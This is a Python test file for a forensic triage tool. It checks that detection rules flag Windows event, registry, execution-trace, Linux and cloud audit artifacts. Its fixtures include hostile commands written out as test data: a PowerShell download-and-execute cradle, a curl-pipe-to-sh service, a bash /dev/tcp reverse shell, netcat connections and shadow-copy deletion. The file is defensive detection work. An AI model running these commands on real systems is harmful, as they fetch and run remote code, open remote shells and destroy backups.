"""Conclusions the triage rules draw, checked on rows the collectors make from independently written source files."""

from __future__ import annotations

import base64
import datetime as dt
import io
import json
import tempfile
import unittest
import zipfile
from pathlib import Path
from xml.sax.saxutils import escape, quoteattr

from rapidtriage.artifacts.cloud.activity import normalize_cloud_audit
from rapidtriage.artifacts.linux import (
    LinuxSystemArtifactsProvider,
    auditd_risk_flags,
    command_risk_flags,
)
from rapidtriage.artifacts.windows.eventlog import WindowsEventLogProvider
from rapidtriage.artifacts.windows.execution.amcache import (
    build_amcache_schema_row_record,
)
from rapidtriage.artifacts.windows.execution.bam_dam import (
    build_bam_dam_schema_entry_record,
)
from rapidtriage.artifacts.windows.execution.shimcache import (
    build_shimcache_schema_entry_record,
)
from rapidtriage.artifacts.windows.registry import WindowsRegistryProvider
from rapidtriage.core.files import run_files_scan
from rapidtriage.core.rules import load_rule_set
from rapidtriage.core.triage_rules import RULE_CLASSES
from rapidtriage.core.triage_rules.catalog import load_catalog
from rapidtriage.core.triage_rules.engine import (
    FLAGS_FILE_NAME,
    TriageInputs,
    run_triage_flags,
)
from rapidtriage.core.triage_rules.stage import limit_messages

SECURITY = ("Security", "Microsoft-Windows-Security-Auditing")
BASE = dt.datetime(2024, 5, 1, 10, 0, tzinfo=dt.timezone.utc)


def event_xml(
    event_id: int,
    record_id: int,
    seconds: float,
    data: list[tuple[str, str]],
    *,
    source: tuple[str, str] = SECURITY,
    computer: str = "WS01",
) -> str:
    """One event as ``wevtutil qe /f:xml`` writes it (MS-EVEN6 2.2.13 Event schema); a nameless item has no Name."""
    channel, provider = source
    moment = (BASE + dt.timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%f0Z")
    items = "".join(f"<Data{f' Name={quoteattr(name)}' if name else ''}>{escape(value)}</Data>" for name, value in data)
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
        f"<Provider Name={quoteattr(provider)}/><EventID>{event_id}</EventID><Version>0</Version><Level>4</Level>"
        f"<TimeCreated SystemTime='{moment}'/><EventRecordID>{record_id}</EventRecordID>"
        f"<Channel>{escape(channel)}</Channel><Computer>{computer}</Computer></System><EventData>{items}</EventData></Event>"
    )


def run_rows(kinds: dict[str, list[dict[str, object]]], *, files: dict[str, object] | None = None, **options: object) -> tuple[dict[str, list[dict[str, object]]], dict[str, object]]:
    """Engine pass over artifact rows: ``({rule id: [flag + kind/index]}, summary)``."""
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        paths: dict[str, Path] = {}
        for kind, rows in kinds.items():
            paths[kind] = root / f"{kind}.json"
            paths[kind].write_text(json.dumps({"artifacts": rows, "record_count": len(rows)}, default=str), encoding="utf-8")
        inputs = TriageInputs(output_dir=root, artifact_payloads=paths, files_payload=files)
        summary = run_triage_flags(inputs, root / "out", source_label="test", **options)
        flags: dict[str, list[dict[str, object]]] = {}
        for line in (root / "out" / FLAGS_FILE_NAME).read_text(encoding="utf-8").splitlines():
            entry = json.loads(line)
            for flag in entry["flags"]:
                flags.setdefault(flag["id"], []).append({**flag, "kind": entry["kind"], "index": entry["record_index"]})
    return flags, summary


def collect_events(*files: list[str], record_detail: str = "triage") -> list[dict[str, object]]:
    """Rows the event log collector makes from exported event files (the pipeline's triage form)."""
    with tempfile.TemporaryDirectory() as temp:
        for index, events in enumerate(files):
            text = "<?xml version='1.0' encoding='utf-8'?><Events>" + "".join(events) + "</Events>"
            (Path(temp) / f"evtx-export-{index}.xml").write_text(text, encoding="utf-8")
        return [record.to_dict() for record in WindowsEventLogProvider(record_detail=record_detail).collect(Path(temp))]


def failed_logon(record_id: int, seconds: float, *, ip: str = "203.0.113.9", user: str = "kim", computer: str = "WS01") -> str:
    data = [("SubjectUserName", "-"), ("TargetUserName", user), ("LogonType", "3"), ("IpAddress", ip)]
    return event_xml(4625, record_id, seconds, data, computer=computer)


def logon(record_id: int, seconds: float, *, ip: str = "203.0.113.9", user: str = "kim", logon_type: str = "10", computer: str = "WS01") -> str:
    data = [("SubjectUserName", "-"), ("TargetUserName", user), ("LogonType", logon_type), ("IpAddress", ip)]
    return event_xml(4624, record_id, seconds, data, computer=computer)


class LogonBurstTests(unittest.TestCase):
    def test_built_in_detection_row_is_not_a_second_failed_logon(self) -> None:
        """MS event 4625: one record per failed attempt; RT-EVTX-FAILED-LOGON adds a row, not an attempt."""
        flags, _ = run_rows({"eventlog": collect_events([failed_logon(100 + i, i) for i in range(5)])})
        self.assertNotIn("eventlog.failed_logon_burst", flags)
        flags, _ = run_rows({"eventlog": collect_events([failed_logon(100 + i, i) for i in range(10)])})
        self.assertEqual({flag["evidence"]["burst_count"] for flag in flags["eventlog.failed_logon_burst"]}, {10})

    def test_two_bursts_without_an_event_between_them_stay_two(self) -> None:
        """Catalogue eventlog.failed_logon_burst: >= 10 failures within 5 minutes; 23 hours apart is not one burst."""
        day = 23 * 3600
        times = [*range(10), *(day + i for i in range(10))]
        rows = collect_events([*(failed_logon(100 + n, s) for n, s in enumerate(times)), logon(200, 12 * 3600)])
        flags, _ = run_rows({"eventlog": rows})
        bursts = {
            (flag["evidence"]["burst_count"], flag["evidence"]["burst_start"][11:19], flag["evidence"]["burst_end"][11:19])
            for flag in flags["eventlog.failed_logon_burst"]
        }
        self.assertEqual(bursts, {(10, "10:00:00", "10:00:09"), (10, "09:00:00", "09:00:09")})
        self.assertNotIn("eventlog.burst_then_success", flags)

    def test_same_account_name_on_many_computers_is_not_one_burst(self) -> None:
        """MS event 4625: Computer names the machine that refused the logon; without a source address it was local."""
        rows = collect_events([failed_logon(100 + i, i, ip="-", user="administrator", computer=f"WS{i:02d}") for i in range(10)])
        self.assertNotIn("eventlog.failed_logon_burst", run_rows({"eventlog": rows})[0])
        rows = collect_events([failed_logon(100 + i, i, ip="-", user="administrator") for i in range(10)])
        flags, _ = run_rows({"eventlog": rows})
        self.assertEqual({flag["evidence"]["computer"] for flag in flags["eventlog.failed_logon_burst"]}, {"ws01"})

    def test_second_copy_of_a_log_file_adds_no_failed_logon(self) -> None:
        """MS-EVEN6 EventRecordID: the same computer, channel, record number and time is the same record."""
        events = [failed_logon(100 + i, i) for i in range(5)]
        self.assertNotIn("eventlog.failed_logon_burst", run_rows({"eventlog": collect_events(events, events)})[0])
        cleared = [failed_logon(100 + i, 60 + i) for i in range(5)]
        flags, _ = run_rows({"eventlog": collect_events(events, cleared)})
        self.assertEqual({flag["evidence"]["burst_count"] for flag in flags["eventlog.failed_logon_burst"]}, {10})

    def test_filtered_export_has_no_record_gap(self) -> None:
        """wevtutil qe /q: only the matching records are exported, so their numbers say nothing about removed ones."""
        flags, _ = run_rows({"eventlog": collect_events([logon(100, 0), logon(900, 60)])})
        self.assertNotIn("eventlog.record_id_gap", flags)

    def test_policy_source_count_is_the_number_of_records(self) -> None:
        """MS event 4688: the audit policy count names records, so a detection row beside one must not add to it."""
        data = [("NewProcessName", r"C:\Windows\System32\certutil.exe"), ("CommandLine", "certutil -urlcache")]
        _, summary = run_rows({"eventlog": collect_events([event_xml(4688, 7, 0, data)])})
        counts = {item["id"]: item["count"] for item in summary["policy_sources"]}
        self.assertEqual(counts["process_creation_4688"], 1)

class DefenderExclusionTests(unittest.TestCase):
    SOURCE = ("Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender")

    def test_empty_exclusion_key_excludes_nothing(self) -> None:
        """MS Defender exclusions: each excluded item is one value named after it; the empty keys are always there."""
        key = r"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender\Exclusions\Extensions"
        empty = f"Windows Registry Editor Version 5.00\r\n\r\n[{key}]\r\n"
        for text, excluded in ((empty, None), (empty + '".ps1"=dword:00000000\r\n', [".ps1"])):
            with tempfile.TemporaryDirectory() as temp:
                (Path(temp) / "defender.reg").write_bytes(b"\xff\xfe" + text.encode("utf-16-le"))
                rows = [record.to_dict() for record in WindowsRegistryProvider().collect(Path(temp))]
            self.assertIn("registry-key", {row["artifact_type"] for row in rows})
            flags, _ = run_rows({"windows-registry": rows})
            found = [flag["evidence"]["excluded"] for flag in flags.get("eventlog.defender_exclusion_added", [])]
            self.assertEqual(found, [excluded] if excluded else [])

    def test_event_5007_is_read_under_its_manifest_field_names(self) -> None:
        """Splunk data source 27f18792 (recorded 5007): the fields are "Old Value" and "New Value", with a space."""
        new_value = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public = 0x0"
        data = [("Product Name", "Microsoft Defender Antivirus"), ("Old Value", ""), ("New Value", new_value)]
        flags, _ = run_rows({"eventlog": collect_events([event_xml(5007, 3745, 0, data, source=self.SOURCE)])})
        self.assertEqual([flag["evidence"]["new_value"] for flag in flags["eventlog.defender_exclusion_added"]], [new_value] )

class ScheduledTaskEventTests(unittest.TestCase):
    # WHY: element order and names of the MS-TSCH 2.4 schema (RegistrationInfo, Triggers, Principals, Settings, Actions).
    TASK = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Date>2024-05-01T19:00:00.0000000</Date><Author>WS01\\kim</Author><URI>\\Updater</URI></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled><UserId>WS01\\kim</UserId></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-21-1-2-3-1001</UserId><LogonType>InteractiveToken</LogonType></Principal></Principals>
  <Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><Hidden>true</Hidden><Enabled>true</Enabled></Settings>
  <Actions Context="Author"><Exec><Command>C:\\Users\\kim\\AppData\\Local\\Temp\\upd.exe</Command><Arguments>/q</Arguments></Exec></Actions>
</Task>"""

    def test_command_of_a_created_task_survives_the_triage_form(self) -> None:
        """MS event 4698 TaskContent is the whole task XML; its Actions element follows every other section."""
        rows = collect_events([event_xml(4698, 9, 0, [("SubjectUserName", "kim"), ("TaskName", r"\Updater"), ("TaskContent", self.TASK)])])
        event = next(row for row in rows if row["artifact_type"] == "eventlog-event")
        self.assertEqual(event["details"]["event_data"]["TaskContent"], self.TASK)
        flags, _ = run_rows({"eventlog": rows})
        self.assertEqual(
            [flag["evidence"]["command"] for flag in flags["eventlog.task_created"]], [r"C:\Users\kim\AppData\Local\Temp\upd.exe /q"]
        )

class SystemTimeEventTests(unittest.TestCase):
    def test_time_service_correction_is_not_a_time_change_flag(self) -> None:
        """MS event 4616: ProcessName is svchost.exe and the subject LOCAL SERVICE when the Windows Time service did it."""

        def changed_by(process: str, sid: str) -> str:
            data = [("SubjectUserSid", sid), ("NewTime", "2024-05-01T10:00:00Z"), ("ProcessName", process)]
            return event_xml(4616, 5, 0, data)

        svchost = r"C:\Windows\System32\svchost.exe"
        cases = ((svchost, "S-1-5-19", 0), (svchost, "S-1-5-21-1-2-3-1001", 1), (r"C:\Windows\System32\cmd.exe", "S-1-5-19", 1))
        for process, sid, expected in cases:
            # WHY: the built-in detection row beside the event is the same evidence a second time.
            rows = collect_events([changed_by(process, sid)])
            self.assertIn("eventlog-detection", [row["artifact_type"] for row in rows])
            self.assertEqual(len(run_rows({"eventlog": rows})[0].get("eventlog.system_time_changed", [])), expected, (process, sid))

    def test_a_new_administrator_is_flagged_once(self) -> None:
        """MS event 4732: one event is one membership change, also when a built-in detection repeats it."""
        data = [("MemberSid", "S-1-5-21-1-2-3-1002"), ("TargetUserName", "Administrators"), ("TargetSid", "S-1-5-32-544")]
        rows = collect_events([event_xml(4732, 5, 0, data)])
        self.assertIn("eventlog-detection", [row["artifact_type"] for row in rows])
        self.assertEqual(len(run_rows({"eventlog": rows})[0]["accounts.admin_added"]), 1)

class ClassicPowerShellTests(unittest.TestCase):
    def engine_event(self, event_id: int, source: tuple[str, str], command: str) -> str:
        context = f"\tNewEngineState=Available\r\n\tHostName=ConsoleHost\r\n\tHostApplication={command}\r\n\tEngineVersion=5.1\r\n"
        return event_xml(event_id, 3, 0, [("", "Available"), ("", "None"), ("", context)], source=source)

    def test_host_application_is_read_from_the_unnamed_values(self) -> None:
        """MS about_Eventlogs, event 400: three Data items without a name; HostApplication is a line of the third."""
        command = "powershell.exe -NonInteractive -w hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
        rows = collect_events([self.engine_event(400, ("Windows PowerShell", "PowerShell"), command)])
        flags, _ = run_rows({"eventlog": rows})
        self.assertEqual([flag["evidence"]["host_application"] for flag in flags["eventlog.suspicious_powershell"]], [command])
        other = collect_events([self.engine_event(400, ("Microsoft-Windows-Kernel-PnP/Configuration", "Microsoft-Windows-Kernel-PnP"), command)])
        self.assertNotIn("eventlog.suspicious_powershell", run_rows({"eventlog": other})[0])

class EncodedCommandTests(unittest.TestCase):
    PAYLOAD = base64.b64encode("Write-Output 'synthetic'".encode("utf-16-le")).decode("ascii")

    def test_every_spelling_powershell_accepts_is_an_encoded_command(self) -> None:
        """PowerShell CommandLineParameterParser.MatchSwitch: "encodedcommand" from its first letter on, "ec", after a dash or "/"."""
        spellings = ["-e", "-ec", "-en", "-enc", "-enco", "-encodedcom", "-EncodedCommand", "/enc", "/ec", "\u2013enc"]
        for switch in spellings:
            data = [("NewProcessName", r"C:\Windows\System32\cmd.exe"), ("CommandLine", f"powershell -nop {switch} {self.PAYLOAD}")]
            rows = [row for row in collect_events([event_xml(4688, 5, 0, data)]) if row["artifact_type"] == "eventlog-event"]
            self.assertEqual(len(run_rows({"eventlog": rows})[0].get("eventlog.encoded_powershell", [])), 1, switch)

    def test_execution_policy_is_no_encoded_command(self) -> None:
        """PowerShell -ExecutionPolicy starts with the same letter and takes a word."""
        for command in ("powershell -ex RemoteSignedPolicyName", "robocopy C:/a D:/b /E SomeVeryLongFileName"):
            data = [("NewProcessName", r"C:\Windows\System32\cmd.exe"), ("CommandLine", command)]
            self.assertNotIn("eventlog.encoded_powershell", run_rows({"eventlog": collect_events([event_xml(4688, 5, 0, data)])})[0])

class ShadowCopyDeletionTests(unittest.TestCase):
    def test_vssadmin_is_recognised_as_windows_records_it(self) -> None:
        """MS event 4688 CommandLine holds the command as started, usually "vssadmin.exe" and often quoted (T1490)."""
        for command in ("vssadmin delete shadows /all", "vssadmin.exe Delete Shadows /All /Quiet", '"C:\\Windows\\system32\\vssadmin.exe" delete shadows /all'):
            data = [("NewProcessName", r"C:\Windows\System32\vssadmin.exe"), ("CommandLine", command)]
            rows = collect_events([event_xml(4688, 5, 0, data)])
            ids = [row["details"]["rule"]["id"] for row in rows if row["artifact_type"] == "eventlog-detection"]
            self.assertEqual(ids, ["RT-EVTX-VSC-DELETION"], command)

class ExecutionTraceTests(unittest.TestCase):
    HIVE = Path("SYSTEM")

    def rows(self, path: str, *, prefetch: str = "") -> dict[str, list[dict[str, object]]]:
        """Hive rows as the native decoders name them, plus one Prefetch row."""
        amcache = {"section": "InventoryApplicationFile", "key_name": "tool", "values": {"LowerCaseLongPath": path.lower()}}
        kernel_path = path.replace("C:", r"\Device\HarddiskVolume3")
        records = [
            build_amcache_schema_row_record(self.HIVE, {}, amcache, 0),
            build_shimcache_schema_entry_record(self.HIVE, {}, {"executable_path": path, "last_mod_date": "2020-01-01T00:00:00Z"}, 1),
            build_bam_dam_schema_entry_record(self.HIVE, {}, {"executable_path": kernel_path, "timestamp": "2024-05-01T10:00:00Z"}, 2),
        ]
        name = path.rsplit("\\", 1)[-1].upper()
        volume = r"\VOLUME{01d9a0b1c2d3e4f5-1a2b3c4d}"
        details = {"executable_hint": name[:29], "executable_reference_path": volume + (prefetch or path[2:]).upper()}
        return {
            "windows-execution": [record.to_dict() for record in records],
            "windows-prefetch": [{"artifact_type": "prefetch-file", "path": f"{name}.pf", "details": details}],
        }

    def test_hive_rows_reach_the_execution_rules(self) -> None:
        """A SYSTEM/Amcache hive gives *-schema-* rows (the *-entry types only come from .reg exports)."""
        flags, _ = run_rows(self.rows(r"C:\Users\kim\Downloads\synctool.exe"))
        runs = {flag["evidence"]["source"]: flag for flag in flags["execution.suspicious_path"]}
        self.assertEqual(sorted(runs), ["bam", "prefetch"])
        self.assertEqual(runs["bam"]["evidence"]["last_run_at"], "2024-05-01T10:00:00Z")
        # WHY: libyal AppCompatCache format: the entry's FILETIME is the file's modification time, no run.
        files = {flag["evidence"]["source"]: flag for flag in flags["execution.presence_suspicious_path"]}
        self.assertEqual(sorted(files), ["amcache", "shimcache"])
        self.assertEqual({flag["grade"] for flag in files.values()}, {"C"})
        self.assertNotIn("last_run_at", files["shimcache"]["evidence"])
        self.assertEqual(files["shimcache"]["evidence"]["timestamp_label"], "file_last_modified")
        self.assertEqual({tuple(flag["evidence"]["sources"]) for flag in flags["execution.multi_source"]}, {("amcache", "bam", "prefetch")})

    def shimcache(self, *entries: tuple[str, str]) -> dict[str, list[dict[str, object]]]:
        """ShimCache rows of (hive, path), and the Prefetch row of another program."""
        rows = [
            build_shimcache_schema_entry_record(Path(hive), {}, {"executable_path": path, "last_mod_date": "2015-03-23T19:56:33Z"}, index).to_dict()
            for index, (hive, path) in enumerate(entries)
        ]
        other = {"artifact_type": "prefetch-file", "path": "OTHER.pf", "details": {"executable_hint": "OTHER.EXE"}}
        return {"windows-execution": rows, "windows-prefetch": [other]}

    def test_files_that_installers_and_servicing_unpack_are_not_flagged(self) -> None:
        """NIST CFReDS "Data Leakage Case" question 11: ShimCache of a normal Windows 7 lists what setup programs unpacked."""
        temp = r"C:\Users\INFORM~1\AppData\Local\Temp"
        paths = (
            temp + r"\B558AAEA-69B7-4E87-8B4D-1DED544E0433\dismhost.exe",
            temp + r"\{B558AAEA-69B7-4E87-8B4D-1DED544E0433}\setup.exe",
            temp + r"\GUMA150.tmp\GoogleUpdateSetup.exe",
            temp + r"\IXP374.TMP\SetupAdmin.exe",
            r"C:\Windows\TEMP\IE1BEEB.tmp\IE11-SUPPORT\IENRCORE.EXE",
            r"C:\Windows\winsxs\Temp\80993D39B364D00137210000F80E440B\B62D303CB364D001_iexplore.exe",
            r"C:\Windows\assembly\tmp\1KKIXJVK\Microsoft.Workflow.Compiler.exe",
        )
        flags, _ = run_rows(self.shimcache(*((r"config\SYSTEM", path) for path in paths)))
        self.assertEqual([rule for rule in flags if rule.startswith("execution.")], [])

    def test_files_a_user_placed_are_flagged_once_over_control_sets_and_the_backup_hive(self) -> None:
        """The same case: files of the suspect in Desktop\\temp, Downloads, the Recycle Bin and on the CD drive D:."""
        paths = [
            r"C:\Users\informant\Desktop\temp\IE11-Windows6.1-x64-en-us.exe",
            r"C:\Users\informant\Downloads\icloudsetup.exe",
            r"C:\$Recycle.Bin\S-1-5-21-1-2-3-1000\$RJEMT64.exe",
            r"D:\setup-copy.exe",
        ]
        hives = (r"config\RegBack\SYSTEM", r"config\RegBack\SYSTEM", r"config\SYSTEM", r"config\SYSTEM")
        flags, _ = run_rows(self.shimcache(*((hive, path) for hive in hives for path in paths)))
        self.assertNotIn("execution.suspicious_path", flags)
        for rule in ("execution.presence_suspicious_path", "execution.cross_mismatch"):
            self.assertEqual([flag["evidence"]["path"] for flag in flags[rule]], paths, rule)
        # WHY: the hive of another computer in the same run is other evidence.
        flags, _ = run_rows(self.shimcache((r"pc1\config\SYSTEM", paths[1]), (r"pc2\config\SYSTEM", paths[1])))
        self.assertEqual(len(flags["execution.presence_suspicious_path"]), 2)

    def test_same_file_name_in_other_folders_corroborates_nothing(self) -> None:
        """Catalogue execution.multi_source speaks of one executable; setup.exe of two folders is two files."""
        rows = self.rows(r"C:\Users\kim\Downloads\setup.exe", prefetch=r"\USERS\KIM\DESKTOP\OTHER\SETUP.EXE")
        self.assertNotIn("execution.multi_source", run_rows(rows)[0])

    def test_long_name_cut_by_prefetch_is_not_missing_there(self) -> None:
        """libscca: the executable name of the header holds 29 characters, so a longer name is stored cut."""
        rows = self.rows(r"C:\Users\kim\Desktop\a_very_long_name_of_a_portable_tool.exe")
        rows["windows-execution"] = rows["windows-execution"][1:2]
        self.assertNotIn("execution.cross_mismatch", run_rows(rows)[0])
        rows["windows-prefetch"][0]["details"]["executable_hint"] = "OTHER.EXE"
        self.assertEqual(len(run_rows(rows)[0]["execution.cross_mismatch"]), 1)

class LinuxServiceTests(unittest.TestCase):
    def test_rsync_is_no_netcat(self) -> None:
        """crontab(5) command field: "nc " inside "rsync " or "sync " is not the program nc."""
        self.assertEqual(command_risk_flags("rsync -a /srv backup:/srv && sync ; "), [])
        for command in ("nc -l 4444", "/usr/bin/nc 203.0.113.9 4444", "cat x|nc 203.0.113.9 4444", "bash -c 'bash -i >&/dev/tcp/203.0.113.9/1'"):
            self.assertEqual(command_risk_flags(command), ["suspicious-command-token"], command)

    def test_audit_record_of_rsync_is_no_netcat(self) -> None:
        """auditd SYSCALL record: comm= and exe= name the program; "nc" inside another word is not nc."""
        self.assertEqual(auditd_risk_flags({"comm": "rsync", "exe": "/usr/bin/rsync", "raw_preview": 'comm="rsync" exe="/usr/bin/rsync"'}), [])
        for program in ("nc", "curl", "socat"):
            record = {"comm": program, "exe": f"/usr/bin/{program}", "raw_preview": f'comm="{program}"'}
            self.assertEqual(auditd_risk_flags(record), ["suspicious-command-token"], program)

    def test_service_unit_reaches_the_autorun_rule_with_its_command(self) -> None:
        """systemd.service(5): ExecStart= may appear several times; the collector keeps each as a list item."""
        with tempfile.TemporaryDirectory() as temp:
            unit = Path(temp) / "etc" / "systemd" / "system" / "updater.service"
            unit.parent.mkdir(parents=True)
            (Path(temp) / "home").mkdir()
            unit.write_text("[Service]\nExecStart=/bin/sh -c 'curl http://203.0.113.9/a | sh'\n[Install]\nWantedBy=multi-user.target\n", encoding="utf-8")
            rows = [record.to_dict() for record in LinuxSystemArtifactsProvider().collect(Path(temp))]
        flags, _ = run_rows({"linux-system": rows})
        found = [flag["evidence"] for flag in flags["antiforensics.linux_autorun_runs_something_changeable"]]
        self.assertEqual([item["command"] for item in found], ["/bin/sh -c 'curl http://203.0.113.9/a | sh'"])
        self.assertEqual([item["schedule"] for item in found], ["multi-user.target"])

class CatalogueCoverageTests(unittest.TestCase):
    # WHY: families whose own artifact rows name no executable: the listed rules read other rows of the same subject.
    NO_READER = frozenset({"antiforensics", "archive", "superfetch"})

    def test_a_family_lists_only_rules_that_read_its_rows(self) -> None:
        """The catalogue offers each listed rule as a filter: one that reads no row type of the family is always 0."""
        for family in load_catalog().families:
            types = family.get("types") or []
            if not types or family["id"] in self.NO_READER:
                continue
            for rule_id in family.get("rules") or []:
                selector = RULE_CLASSES[rule_id].selector
                kinds = selector.kinds or {""}
                self.assertTrue(
                    any(selector.accepts("artifacts", kind, name) for kind in kinds for name in types) or "analysis" in selector.collections,
                    f"{family['id']}: {rule_id}",
                )

    def test_recent_apps_and_jump_lists_reach_their_rules(self) -> None:
        """RecentApps LastAccessedTime is a run; a jump list entry holds the shell link of MS-SHLLINK with its DriveType."""
        app = {"executable_path": r"C:\Users\kim\Downloads\x.exe", "last_run_at": "2017-05-01T10:00:00Z", "timestamp": "2017-05-01T10:00:00Z"}
        entry = {"target_path": r"E:\plans.pdf", "drive_type_name": "removable", "volume_serial_number": "1234-ABCD"}
        flags, _ = run_rows(
            {
                "windows-registry": [{"artifact_type": "recent-apps-entry", "path": "NTUSER.DAT", "details": app}],
                "recent-files": [{"artifact_type": "jumplist-entry", "path": "x.automaticDestinations-ms", "details": entry}],
            }
        )
        self.assertEqual(flags["execution.suspicious_path"][0]["evidence"]["last_run_at"], "2017-05-01T10:00:00Z")
        self.assertEqual(flags["lnk.removable_target"][0]["evidence"]["target"], r"E:\plans.pdf")

def m365_audit(operation: str, hours: float, **fields: str) -> dict[str, object]:
    """One row of the Office 365 Management Activity schema through the cloud audit normaliser."""
    moment = (BASE + dt.timedelta(hours=hours)).strftime("%Y-%m-%dT%H:%M:%S")
    raw = {"CreationTime": moment, "Operation": operation, "UserId": "kim@example.com", "Workload": "SharePoint", **fields}
    return {"artifact_type": "cloud-audit", "path": "m365/audit.json", "details": normalize_cloud_audit(raw, source_path="m365/audit.json")}


class CloudAuditTests(unittest.TestCase):
    ITEM = "https://example.sharepoint.com/Documents/plan.docx"

    def test_removed_anonymous_link_is_no_sharing(self) -> None:
        """Microsoft audit log activities: AnonymousLinkRemoved deletes the link that AnonymousLinkCreated made."""
        rows = [m365_audit("AnonymousLinkCreated", 0, ObjectId=self.ITEM), m365_audit("AnonymousLinkRemoved", 1, ObjectId=self.ITEM)]
        flags, _ = run_rows({"cloud-export": rows})
        self.assertEqual([flag["index"] for flag in flags["cloud.external_share"]], [0])

    def test_failed_sign_in_is_neither_a_sign_in_nor_a_baseline(self) -> None:
        """Microsoft audit log activities: UserLoginFailed is a refused attempt, UserLoggedIn the sign-in."""
        known = [m365_audit("UserLoggedIn", hours, ClientIP="203.0.113.1") for hours in range(5)]
        refused = m365_audit("UserLoginFailed", 6, ClientIP="198.51.100.7")
        self.assertNotIn("cloud.new_device_login", run_rows({"cloud-export": [*known, refused]})[0])
        flags, _ = run_rows({"cloud-export": [refused, *known, m365_audit("UserLoggedIn", 7, ClientIP="198.51.100.7")]})
        self.assertEqual([flag["index"] for flag in flags["cloud.new_device_login"]], [6])

    def test_restored_file_is_not_deleted(self) -> None:
        """Google Drive audit events: "untrash" takes a file back out of the trash that "trash" put it in."""
        rows = [m365_audit(name, hours, ObjectId=self.ITEM) for name, hours in (("download", 0), ("trash", 0.2), ("untrash", 0.4))]
        flags, _ = run_rows({"cloud-export": rows})
        self.assertEqual([flag["index"] for flag in flags["cloud.delete_after_share"]], [1])

    def test_gap_between_photo_and_upload_is_the_same_in_both_directions(self) -> None:
        """Google Takeout photo JSON: 30 days and 1 hour is 30 days, whichever of the two times is earlier."""
        day = 86400
        for taken, created in ((1_700_000_000, 1_700_000_000 + 30 * day + 3600), (1_700_000_000 + 30 * day + 3600, 1_700_000_000)):
            raw = {"photoTakenTime": {"timestamp": str(taken)}, "creationTime": {"timestamp": str(created)}}
            flags, _ = run_rows({"cloud-export": [{"artifact_type": "cloud-file", "path": "a.jpg.json", "details": {"raw": raw}}]})
            self.assertEqual([flag["evidence"]["gap_days"] for flag in flags["cloud.taken_vs_creation_gap"]], [30])

class ShortcutMachineTests(unittest.TestCase):
    def test_long_host_name_is_not_another_machine(self) -> None:
        """MS-SHLLINK 2.5.10 MachineID is a NetBIOS name; MS-NBTE limits it to 15 characters, the event log's Computer is not."""
        rows = {"eventlog": collect_events([logon(1, 0, computer="ACCOUNTING-LAPTOP-07.corp.example")])}
        for machine, flagged in (("accounting-lapt", 0), ("sales-laptop-07", 1)):
            link = {"target_path": r"C:\Data\plan.docx", "tracker_machine_id": machine}
            rows["recent-files"] = [{"artifact_type": "recent-shortcut", "path": "plan.lnk", "details": link}]
            self.assertEqual(len(run_rows(rows)[0].get("lnk.foreign_machine", [])), flagged, machine)

class DriveLetterTests(unittest.TestCase):
    def test_drive_of_unknown_kind_is_not_called_removable(self) -> None:
        """MountedDevices ties a letter to a USB device; without that value "D:" may be a second fixed disk."""
        bag = {"artifact_type": "shellbag-entry", "path": "UsrClass.dat", "details": {"shell_path": "D:\\Work"}}
        flags, _ = run_rows({"windows-shellbags": [bag]})
        self.assertEqual(flags["registry.shellbag_removable_network"][0]["evidence"]["reason"], "시스템 볼륨이 아닌 드라이브 D:(종류 미상)")
        mounted = {"artifact_type": "windows-mounted-device", "path": "SYSTEM", "details": {"drive_letter": "D:", "removable_usb": True}}
        flags, _ = run_rows({"windows-shellbags": [bag], "windows-registry": [mounted]})
        self.assertEqual(flags["registry.shellbag_removable_network"][0]["evidence"]["reason"], "이동식 드라이브 D:")

RDP_CLIENT = ("Microsoft-Windows-TerminalServices-RDPClient/Operational", "Microsoft-Windows-TerminalServices-ClientActiveXCore")
RDP_RCM = ("Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", "Microsoft-Windows-TerminalServices-RemoteConnectionManager")
RDP_LSM = ("Microsoft-Windows-TerminalServices-LocalSessionManager/Operational", "Microsoft-Windows-TerminalServices-LocalSessionManager")


class RemoteDesktopTests(unittest.TestCase):
    def test_reconnect_is_compared_with_the_logon_on_the_same_computer(self) -> None:
        """MS event 4778: the session belongs to the computer that logged it; a logon elsewhere is another session."""

        def reconnect(ip: str) -> str:
            return event_xml(4778, 3, 7200, [("AccountName", "kim"), ("ClientAddress", ip)], computer="SRV01")

        logons = [logon(1, 0, ip="10.0.0.5", computer="SRV01"), logon(2, 3600, ip="10.0.0.99", computer="SRV02")]
        self.assertNotIn("rdp.session_hijack", run_rows({"eventlog": collect_events([*logons, reconnect("10.0.0.5")])})[0])
        flags, _ = run_rows({"eventlog": collect_events([*logons, reconnect("10.0.0.99")])})
        self.assertEqual([flag["evidence"]["previous_logon_ip"] for flag in flags["rdp.session_hijack"]], ["10.0.0.5"])

    def test_authentication_followed_by_a_reconnect_has_its_session(self) -> None:
        """Local Session Manager 25 is the reconnect to an existing session: the authentication 1149 then has no logon 21."""

        def session(event_id: int, record_id: int, seconds: float) -> str:
            data = [("User", r"CORP\kim"), ("SessionID", "3"), ("Address", "10.0.0.5")]
            return event_xml(event_id, record_id, seconds, data, source=RDP_LSM)

        def authenticated(record_id: int, seconds: float) -> str:
            return event_xml(1149, record_id, seconds, [("Param1", "kim"), ("Param2", "CORP"), ("Param3", "10.0.0.5")], source=RDP_RCM)

        events = [authenticated(1, 0), session(21, 1, 5), authenticated(2, 3600), session(25, 2, 3605)]
        self.assertNotIn("rdp.pairing_mismatch", run_rows({"eventlog": collect_events(events)})[0])
        flags, _ = run_rows({"eventlog": collect_events([*events, authenticated(3, 9000)])})
        self.assertEqual({flag["evidence"]["event_id"] for flag in flags["rdp.pairing_mismatch"]}, {"1149"})

    def test_credentials_for_another_server_are_not_the_rdp_logon(self) -> None:
